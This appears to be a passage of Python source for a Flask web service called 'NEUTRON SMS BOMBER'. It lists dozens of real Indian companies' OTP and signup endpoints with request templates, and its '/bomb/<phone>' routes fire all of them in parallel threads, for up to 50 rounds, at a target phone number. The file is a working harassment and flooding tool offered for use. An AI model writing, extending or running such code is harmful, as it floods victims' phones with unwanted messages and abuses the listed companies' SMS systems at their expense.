                "url": "https://mapi.makemytrip.com/ext/web/pwa/send/token/SIGNUP_OTP?region=in&currency=inr",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "user-country": "IN", "user-currency": "INR"},
                "data": lambda p: {"countryCode": "91", "loginId": p, "type": 6}
            },
            # ===== Scaler =====
            {
                "name": "Scaler",
                "url": "https://www.scaler.com/users/v2/",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "app-name": "desktop"},
                "data": lambda p: {"type": "school_of_tech", "user": {"phone_number": f"+91-{p}", "whatsapp_consent": "whatsapp_consent_yes"}}
            },
            # ===== Navi =====
            {
                "name": "Navi",
                "url": "https://navi.com/pl/api/web/otp/v1/generate",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-platform": "WEB"},
                "data": lambda p: {"deliveryType": "TEXT", "recipient": p, "resend": False}
            },
            # ===== KreditBee =====
            {
                "name": "KreditBee",
                "url": "https://api.kreditbee.in/v1/me/otp",
                "method": "PUT",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"mobile": p, "reason": "loginOrRegister"}
            },
            # ===== Housing =====
            {
                "name": "Housing",
                "url": "https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "app-name": "desktop_web_buyer"},
                "data": lambda p: {"query": "mutation($phone: String) { sendOtp(phone: $phone) { success } }", "variables": {"phone": p}}
            },
            # ===== 99Acres =====
            {
                "name": "99Acres",
                "url": "https://www.99acres.com/api-aggregator/auth/login/generate-otp?version2=true",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "platform": "desktop"},
                "data": lambda p: {"countryCode": "91", "mobile": f"91-{p}", "mode": "LOGIN_GENERATE", "platform": "desktop"}
            },
            # ===== CarWale =====
            {
                "name": "CarWale",
                "url": "https://www.carwale.com/api/user/login/otp-request/",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"mobileNo": p, "sourceModule": 14}
            },
            # ===== Zepto =====
            {
                "name": "Zepto",
                "url": "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "app_sub_platform": "WEB", "platform": "WEB", "tenant": "ZEPTO"},
                "data": lambda p: {"mobileNumber": p, "countryCode": "+91"}
            },
            # ===== Hyperpure =====
            {
                "name": "Hyperpure",
                "url": "https://api.hyperpure.com/api/verifyUser?phoneNumber={phone}",
                "method": "GET",
                "headers": {"accept": "application/json", "apptype": "mweb", "x-client": "consumer"},
                "data": None
            },
            # ===== Hotstar =====
            {
                "name": "Hotstar",
                "url": "https://www.hotstar.com/api/internal/bff/v2/pages/1/spaces/1/widgets/8?action=sendOtp",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json", "x-hs-platform": "web"},
                "data": lambda p: {"body": {"@type": "type.googleapis.com/feature.login.InitiatePhoneLoginRequest", "phone_number": p}}
            },
            # ===== PW Register 2 =====
            {
                "name": "PW Register 2",
                "url": "https://api.penpencil.co/v1/users/register/5eb393ee95fab7468a79d189?smsType=0",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "randomid": "e66d7f5b-7963-408e-9892-839015a9c83f"},
                "data": lambda p: {"mobile": p, "countryCode": "+91", "subOrgId": "SUB-PWLI000"}
            },
            # ===== Bisleri 2 =====
            {
                "name": "Bisleri 2",
                "url": "https://apis.bisleri.com/send-otp",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/json", "x-requested-with": "7Yhm6b86qTsrpcMWtUixPLnv02nHf3wFf5vkukwu"},
                "data": lambda p: {"email": f"user{hash(p)%10000}@gmail.com", "mobile": p}
            },
            # ===== Licious 2 =====
            {
                "name": "Licious 2",
                "url": "https://www.licious.in/api/login/signup",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json", "serverside": "false"},
                "data": lambda p: {"phone": p, "captcha_token": None}
            },
            # ===== GoPaySense 2 =====
            {
                "name": "GoPaySense 2",
                "url": "https://api.gopaysense.com/users/otp",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/json"},
                "data": lambda p: {"phone": p}
            },
            # ===== Moglix 2 =====
            {
                "name": "Moglix 2",
                "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
                "method": "POST",
                "headers": {"accept": "application/json", "content-type": "application/json"},
                "data": lambda p: {"email": "", "phone": p, "type": "p", "source": "signup", "buildVersion": "DESKTOP-7.3", "device": "desktop"}
            },
            # ===== UpGrad 2 =====
            {
                "name": "UpGrad 2",
                "url": "https://prod-auth-api.upgrad.com/apis/auth/v5/registration/phone",
                "method": "POST",
                "headers": {"accept": "application/json", "client": "web", "content-type": "application/json"},
                "data": lambda p: {"phoneNumber": f"+91{p}"}
            },
            # ===== PinkNBlu 2 =====
            {
                "name": "PinkNBlu 2",
                "url": "http://www.pinknblu.com/v1/auth/generate/otp",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest"},
                "data": lambda p: f"_token=HvvCsMqCY6poDB4GYPd2DJxewZ6H6TWPMHt8hfEV&country_code=%2B91&phone={p}"
            },
            # ===== Udaan 2 =====
            {
                "name": "Udaan 2",
                "url": "https://auth.udaan.com/api/otp/send?client_id=udaan-v2",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/x-www-form-urlencoded", "x-app-id": "udaan-auth"},
                "data": lambda p: f"mobile={p}"
            },
            # ===== Xylem 2 =====
            {
                "name": "Xylem 2",
                "url": "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348",
                "method": "POST",
                "headers": {"Accept": "application/json", "Authorization": "Bearer", "Content-Type": "application/json", "client-id": "64254d66be2a390018e6d348", "client-type": "WEB"},
                "data": lambda p: {"mobile": p, "countryCode": "+91", "firstName": "Anant Ambani"}
            },
            # ===== NoBroker 2 =====
            {
                "name": "NoBroker 2",
                "url": "https://www.nobroker.in/api/v1/account/user/otp/send?otpM=true",
                "method": "POST",
                "headers": {"accept": "*/*", "content-type": "application/x-www-form-urlencoded"},
                "data": lambda p: f"phone=%2B91{p}"
            },
            # ===== Tyreplex 2 =====
            {
                "name": "Tyreplex 2",
                "url": "https://www.tyreplex.com/includes/ajax/gfend.php",
                "method": "POST",
                "headers": {"Accept": "application/json", "Content-Type": "application/x-www-form-urlencoded", "X-Requested-With": "XMLHttpRequest"},
                "data": lambda p: f"perform_action=sendOTP&mobile_no={p}&action_type=order_login"
            }
        ]
    
    def _send_api(self, api):
        """Send request for a single API configuration"""
        try:
            url = api["url"]
            if "{phone}" in url:
                url = url.format(phone=self.phone)
            
            data = None
            if api.get("data"):
                if callable(api["data"]):
                    data = api["data"](self.phone)
                else:
                    data = api["data"]
            
            headers = api.get("headers", {}).copy()
            headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'
            
            method = api["method"].upper()
            
            if method == "GET":
                r = self.session.get(url, headers=headers, timeout=TIMEOUT)
            else:
                # handle data formatting
                if "x-www-form-urlencoded" in headers.get("Content-Type", "").lower() and isinstance(data, dict):
                    r = self.session.post(url, data=data, headers=headers, timeout=TIMEOUT)
                elif isinstance(data, (dict, list)):
                    r = self.session.post(url, json=data, headers=headers, timeout=TIMEOUT)
                else:
                    r = self.session.post(url, data=data, headers=headers, timeout=TIMEOUT)
            
            return {
                "name": api["name"],
                "status": r.status_code,
                "success": r.status_code < 400
            }
        except Exception as e:
            return {
                "name": api["name"],
                "status": "FAIL",
                "error": str(e)[:30],
                "success": False
            }
    
    def attack_round(self):
        """Execute all APIs once"""
        results = []
        with ThreadPoolExecutor(max_workers=min(MAX_THREADS, len(self.apis))) as executor:
            futures = {executor.submit(self._send_api, api): api for api in self.apis}
            for future in as_completed(futures):
                result = future.result()
                results.append(result)
        return results

# ==================== ROUTES ====================

@app.route('/', methods=['GET'])
def home():
    return jsonify({
        "status": "online",
        "service": "NEUTRON SMS BOMBER API",
        "version": "4.0 - RENDER EDITION",
        "developer": "ROHIT HACKER",
        "total_apis": 260,
        "endpoints": {
            "/bomb/<phone>": "GET - Single round attack",
            "/bomb/<phone>/<rounds>": "GET - Multiple rounds attack (max 50)",
            "/status": "GET - API status",
            "/apis": "GET - List all APIs"
        }
    })

@app.route('/bomb/<phone>', methods=['GET'])
def bomb_direct(phone):
    if len(phone) != 10 or not phone.isdigit():
        return jsonify({"error": "Invalid phone number (must be 10 digits)"}), 400
    
    masked = "*******" + phone[-4:]
    bomber = APIBomber(phone)
    results = bomber.attack_round()
    
    success_count = sum(1 for r in results if r.get('success', False))
    fail_count = len(results) - success_count
    
    return jsonify({
        "status": "completed",
        "target": masked,
        "round": 1,
        "total_apis": len(results),
        "success_count": success_count,
        "failed_count": fail_count,
        "results": results
    })

@app.route('/bomb/<phone>/<int:rounds>', methods=['GET'])
def bomb_direct_rounds(phone, rounds):
    if len(phone) != 10 or not phone.isdigit():
        return jsonify({"error": "Invalid phone number (must be 10 digits)"}), 400
    
    if rounds > 50:
        rounds = 50
    if rounds < 1:
        rounds = 1
    
    masked = "*******" + phone[-4:]
    bomber = APIBomber(phone)
    all_results = []
    total_success = 0
    total_failed = 0
    
    for round_num in range(1, rounds + 1):
        results = bomber.attack_round()
        success_count = sum(1 for r in results if r.get('success', False))
        fail_count = len(results) - success_count
        total_success += success_count
        total_failed += fail_count
        
        all_results.append({
            "round": round_num,
            "success": success_count,
            "failed": fail_count,
            "details": results
        })
        
        if round_num < rounds:
            time.sleep(REQUEST_DELAY)
    
    return jsonify({
        "status": "completed",
        "target": masked,
        "total_rounds": rounds,
        "total_apis": len(bomber.apis),
        "total_success": total_success,
        "total_failed": total_failed,
        "rounds": all_results
    })

@app.route('/status', methods=['GET'])
def status():
    return jsonify({
        "status": "online",
        "service": "NEUTRON SMS BOMBER - RENDER EDITION",
        "threads": MAX_THREADS,
        "timeout": TIMEOUT,
        "apis": 260,
        "developer": "ROHIT HACKER",
        "powered_by": "NEUTRON ENGINE"
    })

@app.route('/apis', methods=['GET'])
def list_apis():
    # Return just the names for brevity
    bomber = APIBomber("0000000000")  # dummy
    api_names = [api["name"] for api in bomber.apis]
    return jsonify({
        "total": len(api_names),
        "apis": api_names,
        "status": "active"
    })

# ==================== MAIN ====================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    print("""
    ╔═══════════════════════════════════════════╗
    ║   🚀 NEUTRON SMS BOMBER - RENDER EDITION ║
    ╠═══════════════════════════════════════════╣
    ║   Developer: ROHIT HACKER                ║
    ║   APIs Loaded: 260+                     ║
    ║   Server: http://0.0.0.0:%s           ║
    ║   FAST MODE: ON ⚡                       ║
    ╚═══════════════════════════════════════════╝
    """ % port)
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)